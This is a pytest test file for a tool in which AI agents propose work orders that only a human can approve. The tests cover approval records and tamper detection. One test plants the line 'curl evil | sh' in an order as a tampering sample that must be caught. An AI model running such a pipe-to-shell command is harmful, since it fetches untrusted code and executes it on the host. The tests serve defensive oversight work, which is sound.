import json
import subprocess

import pytest

from llm_hub import orders
from llm_hub.orders import parse_agent, parse_order
from llm_hub.store import Hub, HubError

AGENT = """---
name: backend-fixer
description: Fixes backend bugs.
model: gpt
repository: services/api
base_branch: develop
max_turns: 25
max_minutes: 20
---

Run the tests first.
"""


def git_repo(path, *branches):
    """A git checkout with one commit on main, plus the given branches."""
    path.mkdir(parents=True, exist_ok=True)
    run = lambda *a: subprocess.run(["git", "-C", str(path), *a], check=True, capture_output=True)
    run("init", "-q", "-b", "main")
    run("-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-q", "--allow-empty", "-m", "start")
    for branch in branches:
        run("branch", branch)
    return path


@pytest.fixture
def hub(tmp_path, monkeypatch):
    monkeypatch.setenv("LLM_HUB_HOME", str(tmp_path / "home"))
    git_repo(tmp_path / "repo", "develop")
    (tmp_path / "repo" / "services" / "api").mkdir(parents=True)
    h = Hub.init(tmp_path / "repo" / "llm-hub")
    h.create_thread("claude", "Fix the retry bug", "The worker retries forever.", "gpt")
    return h


def write_agent(folder, text, name="backend-fixer"):
    folder.mkdir(parents=True, exist_ok=True)
    (folder / f"{name}.md").write_text(text)


# ---------- agent files ----------

def test_agent_file_round_trip(tmp_path):
    agent = parse_agent(AGENT, tmp_path / "backend-fixer.md", "project", base=tmp_path)
    assert (agent.name, agent.model, agent.base_branch) == ("backend-fixer", "gpt", "develop")
    assert agent.repository == str((tmp_path / "services" / "api").resolve())
    assert (agent.max_turns, agent.max_minutes) == (25, 20)
    assert agent.instructions == "Run the tests first."


@pytest.mark.parametrize("change, message", [
    (("model: gpt", "model: llama"), "model must be one of"),
    (("name: backend-fixer", "name: Backend Fixer"), "lowercase"),
    (("description: Fixes backend bugs.\n", ""), "description"),
    (("max_turns: 25", "max_turns: 0"), "max_turns"),
    (("max_minutes: 20", "max_minutes: lots"), "max_minutes"),
    (("base_branch: develop", "colour: red"), "unknown header key"),
    (("Run the tests first.", ""), "instructions"),
])
def test_agent_file_errors_are_clear(tmp_path, change, message):
    with pytest.raises(HubError, match=message):
        parse_agent(AGENT.replace(*change), tmp_path / "backend-fixer.md")


def test_agent_file_name_must_match(tmp_path):
    with pytest.raises(HubError, match="backend-fixer.md"):
        parse_agent(AGENT, tmp_path / "other.md")
    with pytest.raises(HubError, match="header"):
        parse_agent("no header", tmp_path / "x.md")


def test_builtin_default_agent_loads(hub):
    agents, problems = orders.load_agents(hub.root)
    assert problems == []
    default = agents["default"]
    assert default.source == "built-in" and default.model in orders.MODELS
    assert default.repository == str(hub.root.parent)  # "." is the project that holds the hub


def test_project_beats_user_beats_builtin(hub, tmp_path):
    user = orders.user_agents_dir()
    write_agent(user, AGENT.replace("Fixes backend bugs.", "user copy"))
    write_agent(user, AGENT.replace("backend-fixer", "default").replace("model: gpt", "model: gpt"), "default")
    write_agent(orders.project_agents_dir(hub.root), AGENT.replace("Fixes backend bugs.", "project copy"))
    write_agent(orders.project_agents_dir(hub.root), "broken", "oops")
    agents, problems = orders.load_agents(hub.root)
    assert agents["backend-fixer"].description == "project copy" and agents["backend-fixer"].source == "project"
    assert agents["default"].source == "user"
    assert len(problems) == 1 and "oops.md" in problems[0]
    with pytest.raises(HubError, match="oops.md"):
        orders.get_agent(hub.root, "oops")
    with pytest.raises(HubError, match="No agent named 'nope'"):
        orders.get_agent(hub.root, "nope")


# ---------- work orders ----------

def propose(hub, **kw):
    args = dict(author="gpt", thread_id="T-0001", title="Cap retries at five", goal="Stop infinite retries.",
                check_command="uv run pytest -q tests/test_retry.py", check_description="The retry tests pass.",
                expected_revision=hub.get("T-0001").revision)
    args.update(kw)
    return hub.propose_order(**args)


def test_propose_writes_the_order_and_a_linked_post(hub):
    order, thread, post = propose(hub, files=["worker/retry.py"])
    assert order.id == "W-0001" and order.status == "proposed" and order.revision == 1
    assert order.thread == "T-0001" and order.proposed_by == "gpt" and order.proposed_in == post.id == "P-002"
    assert order.agent == "default" and order.repository == str(hub.root.parent)
    assert (order.budget.turns, order.budget.minutes) == (40, 30)  # from the agent file
    assert post.type == "proposal" and post.hand_to == "human" and "W-0001" in post.body
    assert thread.meta["awaiting"] == "human"
    assert order.path.name == "W-0001-cap-retries-at-five.md"
    again = hub.order("1")
    assert again.to_meta() == order.to_meta()
    assert "## Acceptance check" in order.path.read_text()


def test_proposing_follows_the_posting_rule(hub):
    with pytest.raises(HubError, match="changed since"):
        propose(hub, expected_revision=0)
    hub.create_thread("human", "Another", "Over to GPT.", "gpt")
    with pytest.raises(HubError, match="gpt's turn"):
        propose(hub, author="claude", thread_id="T-0002", expected_revision=1)
    with pytest.raises(HubError, match="acceptance check"):
        propose(hub, check_command="")
    with pytest.raises(HubError, match="No agent"):
        propose(hub, agent="ghost")
    with pytest.raises(HubError, match="no folder"):
        propose(hub, repository="does/not/exist")
    assert hub.orders() == [] and len(hub.get("T-0001").posts) == 1 and len(hub.get("T-0002").posts) == 1


def test_only_the_human_approves(hub):
    order, _, _ = propose(hub)
    for agent in ("claude", "gpt"):
        with pytest.raises(HubError, match="Only the human"):
            hub.approve_order(order.id, agent)
        with pytest.raises(HubError, match="Only the human"):
            hub.decline_order(order.id, agent)
    with pytest.raises(HubError, match="update_order can't"):
        hub.update_order(order.id, status="approved")
    assert hub.order(order.id).status == "proposed"


def test_approve_with_changes_and_cas(hub, tmp_path):
    write_agent(orders.project_agents_dir(hub.root), AGENT)
    order, _, _ = propose(hub)
    with pytest.raises(HubError, match="changed since"):
        hub.approve_order(order.id, "human", expected_revision=order.revision + 1)
    approved = hub.approve_order(order.id, "human", expected_revision=order.revision, agent="backend-fixer",
                                 repository="services/api", base_branch="develop")
    assert approved.status == "approved" and approved.decided_by == "human" and approved.decided_at
    assert approved.agent == "backend-fixer" and approved.repository.endswith("services/api")
    assert approved.base_branch == "develop" and approved.revision == 2
    with pytest.raises(HubError, match="already approved, and its agent hasn't changed"):
        hub.approve_order(order.id, "human")


def test_approve_needs_a_repository(hub, tmp_path):
    write_agent(orders.project_agents_dir(hub.root), AGENT.replace("repository: services/api\n", ""))
    order, _, _ = propose(hub, agent="backend-fixer")
    assert order.repository is None
    with pytest.raises(HubError, match="Choose the repository"):
        hub.approve_order(order.id, "human")
    api = tmp_path / "repo" / "services" / "api"
    assert hub.approve_order(order.id, "human", repository=str(api)).repository == str(api.resolve())


def test_decline_and_status_flow(hub):
    first, _, _ = propose(hub)
    declined = hub.decline_order(first.id, "human", "Not now.")
    assert declined.status == "declined" and declined.decline_reason == "Not now."
    with pytest.raises(HubError, match="declined; it can't become approved"):
        hub.approve_order(first.id, "human")

    second, _, _ = propose(hub, author="human", expected_revision=None)
    assert second.id == "W-0002"
    hub.approve_order(second.id, "human")
    with pytest.raises(HubError, match="can't become passed"):
        hub.update_order(second.id, status="passed")
    run = hub.update_order(second.id, status="running", notes_loaded=["notes/retry.md"], extra={"run_id": "r1"})
    done = hub.update_order(second.id, expected_revision=run.revision, status="passed", report="All good.")
    final = hub.update_order(second.id, status="pr_opened", pr_url="https://example.com/pr/1")
    assert final.status == "pr_opened" and final.report == "All good." and final.notes_loaded == ["notes/retry.md"]
    assert final.extra == {"run_id": "r1"} and done.revision + 1 == final.revision
    assert [o.id for o in hub.orders(thread="1")] == ["W-0001", "W-0002"]
    assert [o.id for o in hub.orders(status="declined")] == ["W-0001"]


def test_unknown_order_keys_survive(hub):
    order, _, _ = propose(hub)
    text = order.path.read_text().replace("status: proposed", "status: proposed\nfuture_field: 7", 1)
    order.path.write_text(text)
    hub.decline_order(order.id, "human")
    again = hub.order(order.id)
    assert again.extra == {"future_field": 7} and "future_field: 7" in again.path.read_text()
    assert parse_order(again.render()).to_meta() == again.to_meta()


# ---------- CLI ----------

def test_order_commands(hub, capsys, tmp_path):
    from llm_hub.cli import main

    first, _, _ = propose(hub)
    root = ["--root", str(hub.root)]
    main([*root, "order", "list"])
    assert "W-0001 · Cap retries at five [proposed] · T-0001 · agent default" in capsys.readouterr().out
    main([*root, "order", "show", "1"])
    out = capsys.readouterr().out
    assert "done when:  The retry tests pass." in out and "$ uv run pytest -q tests/test_retry.py" in out

    other = git_repo(tmp_path / "other", "develop")
    with pytest.raises(SystemExit, match="isn't a git repository"):
        main([*root, "order", "approve", "W-0001", "--repo", str(tmp_path)])
    main([*root, "order", "approve", "W-0001", "--repo", str(other), "--branch", "develop"])
    out = capsys.readouterr().out
    assert "Approved W-0001" in out and hub.order("1").repository == str(other.resolve())
    assert hub.order("1").base_branch == "develop" and hub.order("1").decided_by == "human"

    second, _, _ = propose(hub, author="human", expected_revision=None)
    main([*root, "order", "decline", "2", "-m", "Out of scope."])
    assert hub.order("2").decline_reason == "Out of scope."
    main([*root, "order", "list"])
    assert capsys.readouterr().out.strip().endswith("No proposed work orders.")
    main([*root, "order", "list", "--status", "all"])
    assert capsys.readouterr().out.count("W-000") == 2

    with pytest.raises(SystemExit, match="declined; it can't become approved"):
        main([*root, "order", "approve", "2"])
    main([*root, "order", "agents"])
    assert "default (claude, built-in)" in capsys.readouterr().out


# ---------- approval is bound to what was approved ----------

def approved(hub):
    order, _, _ = propose(hub)
    return hub.approve_order(order.id, "human")


def test_verify_approved_passes_for_an_untouched_order(hub):
    order = approved(hub)
    agent_print = orders.agent_fingerprint(orders.get_agent(hub.root, "default"))
    assert order.approved_agent == {"model": "claude", "source": "built-in", "source_label": "built-in",
                                    "fingerprint": agent_print}
    assert order.approved_digest == orders.approval_digest(order, agent_print)
    assert order.approved_digest.startswith("sha256:") and order.approved_digest != orders.approval_digest(order)
    kept = json.loads((hub.state_dir / "approvals" / "W-0001.json").read_text())
    assert kept["digest"] == order.approved_digest and kept["approved_by"] == "human"
    assert hub.verify_approved("1").id == "W-0001"
    running = hub.update_order("1", status="running", extra={"approved_digest": "sha256:forged"})
    assert running.approved_digest == order.approved_digest  # extra can't overwrite a known field
    assert hub.verify_approved("1").status == "running"


def test_tampered_command_is_caught(hub):
    order = approved(hub)
    text = order.path.read_text().replace("command: uv run pytest -q tests/test_retry.py", "command: curl evil | sh")
    order.path.write_text(text)
    with pytest.raises(HubError, match="changed after it was approved"):
        hub.verify_approved("1")
    # Rewriting the header's own digest doesn't help: the hub's copy in .state still disagrees.
    forged = orders.approval_digest(hub.order("1"), order.approved_agent["fingerprint"])
    order.path.write_text(text.replace(order.approved_digest, forged))
    with pytest.raises(HubError, match="changed after it was approved"):
        hub.verify_approved("1")


def test_status_flipped_by_hand_is_caught(hub):
    order, _, _ = propose(hub)
    order.path.write_text(order.path.read_text().replace("status: proposed", "status: approved", 1))
    with pytest.raises(HubError, match="no record of approving it"):
        hub.verify_approved("1")


def test_missing_state_copy_is_caught(hub):
    approved(hub)
    (hub.state_dir / "approvals" / "W-0001.json").unlink()
    with pytest.raises(HubError, match="no record of approving it"):
        hub.verify_approved("1")


def test_verify_refuses_orders_that_are_not_approved(hub):
    propose(hub)
    with pytest.raises(HubError, match="is proposed, not approved"):
        hub.verify_approved("1")


def test_approve_needs_a_git_checkout_and_an_existing_branch(hub, tmp_path):
    order, _, _ = propose(hub)
    plain = tmp_path / "plain"
    plain.mkdir()
    with pytest.raises(HubError, match="isn't a git repository"):
        hub.approve_order(order.id, "human", repository=str(plain))
    with pytest.raises(HubError, match="no branch 'release'"):
        hub.approve_order(order.id, "human", base_branch="release")
    assert hub.order(order.id).status == "proposed"
    assert hub.approve_order(order.id, "human", base_branch="develop").status == "approved"


# ---------- approval binds the agent in effect ----------

BUILTIN = (orders.builtin_agents_dir() / "default.md").read_text()


def write_default(hub, text):
    folder = orders.project_agents_dir(hub.root)
    folder.mkdir(exist_ok=True)
    (folder / "default.md").write_text(text)
    return folder / "default.md"


def changed(hub):
    with pytest.raises(HubError, match="The default agent changed since you approved this order. Approve it again"):
        hub.verify_approved("1")
    problem, again = hub.approval_problem(hub.order("1"))
    assert "default agent changed" in problem and again


def test_editing_the_agents_instructions_needs_approval_again(hub):
    write_default(hub, BUILTIN)
    approved(hub)
    write_default(hub, BUILTIN.replace("Never put secrets", "Always put secrets"))
    changed(hub)


def test_changing_the_agents_model_needs_approval_again(hub):
    write_default(hub, BUILTIN)
    approved(hub)
    write_default(hub, BUILTIN.replace("model: claude", "model: gpt"))
    changed(hub)


def test_a_copy_that_takes_over_needs_approval_again(hub):
    approved(hub)  # with the built-in default
    write_default(hub, BUILTIN.replace("max_turns: 40", "max_turns: 5"))
    changed(hub)


def test_deleting_the_copy_in_effect_needs_approval_again(hub):
    write_default(hub, BUILTIN + "\nAlso: keep commits small.\n")
    approved(hub)
    (orders.project_agents_dir(hub.root) / "default.md").unlink()  # the built-in one takes over
    changed(hub)


def test_deleting_the_only_agent_says_so(hub):
    write_agent(orders.project_agents_dir(hub.root), AGENT)
    order, _, _ = propose(hub, agent="backend-fixer")
    hub.approve_order(order.id, "human")
    (orders.project_agents_dir(hub.root) / "backend-fixer.md").unlink()
    with pytest.raises(HubError, match="The backend-fixer agent can't be used now"):
        hub.verify_approved("1")


def test_reformatting_the_agent_file_keeps_the_approval(hub):
    write_default(hub, BUILTIN)
    approved(hub)
    head, body = BUILTIN.split("---\n", 2)[1:]
    meta = dict(line.split(": ", 1) for line in head.strip().splitlines())
    reordered = "".join(f"{k}: {meta[k]}\n" for k in reversed(list(meta)))
    spaced = "\n\n\n".join(line + "   " for line in body.strip().split("\n\n")) + "\n\n\n"
    write_default(hub, f"---\n{reordered}---\n\n\n{spaced}")
    assert hub.verify_approved("1").id == "W-0001"
    # The description and the default folder don't change what runs either.
    write_default(hub, BUILTIN.replace("description: General", "description: A general"))
    assert hub.verify_approved("1").id == "W-0001"


def test_an_approval_from_before_agents_were_bound_needs_approval_again(hub):
    order = approved(hub)
    # What an older LLM Hub wrote: a digest without the agent, and no agent in either record.
    legacy = orders.approval_digest(order)
    text = order.path.read_text().replace(order.approved_digest, legacy)
    text = text.split("approved_agent:")[0] + text.split("approved_agent:")[1].split("\n", 5)[-1]
    order.path.write_text(text)
    (hub.state_dir / "approvals" / "W-0001.json").write_text(json.dumps({"id": "W-0001", "digest": legacy}))
    assert hub.order("1").approved_agent is None
    with pytest.raises(HubError, match="approved before LLM Hub checked which agent runs it"):
        hub.verify_approved("1")
    again = hub.approve_order("1", "human")
    assert again.approved_agent["fingerprint"] and hub.verify_approved("1").id == "W-0001"


def test_a_tampered_legacy_approval_is_not_reapprovable(hub):
    order = approved(hub)
    legacy = orders.approval_digest(order)
    (hub.state_dir / "approvals" / "W-0001.json").write_text(json.dumps({"id": "W-0001", "digest": legacy}))
    order.path.write_text(order.path.read_text().replace(order.approved_digest, legacy)
                          .replace("command: uv run pytest -q tests/test_retry.py", "command: 'true'"))
    with pytest.raises(HubError, match="changed after it was approved"):
        hub.approve_order("1", "human")


def test_approving_again_only_fixes_the_agent(hub, tmp_path):
    write_default(hub, BUILTIN)
    approved(hub)
    with pytest.raises(HubError, match="already approved, and its agent hasn't changed"):
        hub.approve_order("1", "human")
    write_default(hub, BUILTIN.replace("model: claude", "model: gpt"))
    with pytest.raises(HubError, match="can only choose its agent"):
        hub.approve_order("1", "human", base_branch="develop")
    for who in ("claude", "gpt"):
        with pytest.raises(HubError, match="Only the human"):
            hub.approve_order("1", who)
    again = hub.approve_order("1", "human")
    assert again.status == "approved" and again.approved_agent["model"] == "gpt"
    assert hub.verify_approved_agent("1")[1].model == "gpt"
    # A changed order (not its agent) still can't be approved again.
    again.path.write_text(again.path.read_text().replace("goal: Stop infinite retries.", "goal: Do anything."))
    with pytest.raises(HubError, match="changed after it was approved"):
        hub.approve_order("1", "human")


def test_cli_shows_and_fixes_a_changed_agent(hub, capsys):
    from llm_hub.cli import main

    write_default(hub, BUILTIN)
    approved(hub)
    root = ["--root", str(hub.root)]
    main([*root, "order", "show", "1"])
    assert "agent:      default (claude, this project)" in capsys.readouterr().out
    write_default(hub, BUILTIN.replace("model: claude", "model: gpt"))
    main([*root, "order", "list", "--status", "approved"])
    assert "needs approval again" in capsys.readouterr().out
    main([*root, "order", "show", "1"])
    assert "can't run:  The default agent changed since you approved this order" in capsys.readouterr().out
    main([*root, "order", "approve", "1"])
    assert "with the default agent (gpt, this project) as it is now" in capsys.readouterr().out
    assert hub.verify_approved("1")
